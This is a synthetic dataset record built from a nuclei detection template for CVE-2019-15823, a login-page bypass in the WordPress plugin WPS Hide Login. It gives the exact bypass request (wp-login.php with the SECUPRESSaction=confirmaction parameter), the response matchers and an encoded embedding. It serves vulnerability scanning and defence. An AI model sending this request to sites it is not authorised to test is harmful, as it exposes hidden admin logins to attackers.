# Slot: 4703bcf583bafbbe
## Domain
security/nuclei/high

## Invariant
WPS Hide Login <= 1.5.2.2  - Login Page Bypass

## Context
tags: cve, cve2019, wordpress, wp-plugin, wp, disclosure, wps-hide-login, vuln
cwe: 
provenance: nuclei-templates/http/cves/2019/CVE-2019-15823.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}']
- mimic:http_request method=GET paths=['{{BaseURL}}/wp-login.php?SECUPRESSaction=confirmaction']

## Gate
- word part=response values=['wps-hide'] cond=or
- dsl part=body values=['status_code == 200', "contains(body, 'Username or Email Address</label>')", "contains(body, 'wp-login-lost-password')"] cond=and

## Embedding
9e78+wUE/Ab7BAcOChL78fIQ/AUR/RPo6vv+APLb+9r+6h0H9P8ABxIB8ewC+RP8EfcQCwMWFfchBt8V+/zBFQkS/tv6/urtBAoUHgD1DvUEEP3tDfoRBgvo980h++f2HwPif/sBAvkf8u/1CwYnBx7vAfQDAfwh/fMnEP0WEB4IGPwADwMW8fgTFu/3DPPm9iHoEP3p+y7Z8fUNBBL/DA737x781xYJ8+/r/PrfAfsFEvcC5vbiE/v6AP8VIOfgzOMFC/73At0q/fkJ5RwG9Qr06AAF8f4B5iMaBewC8IboAArx6frz7QcbJd7rBRMp9gEJE+0H9A8GMgsR9wcUAtEbC+gF/vcADPjWAPkJDwgJH/8LIBru/vvmBf/37/IICQPzMvz4LQbrBRHz//sFEP4P+PsZAeobFOzp7dwK/4/6CR75/P/d2uT4Cv4KABUD+w8R5fI2Efz2BBobC/PqJwgJAg34F+boCvkCBNUQCBsFEgP//RAgENb3BwQIDhL0

## Metadata
- source: marked
- severity: high
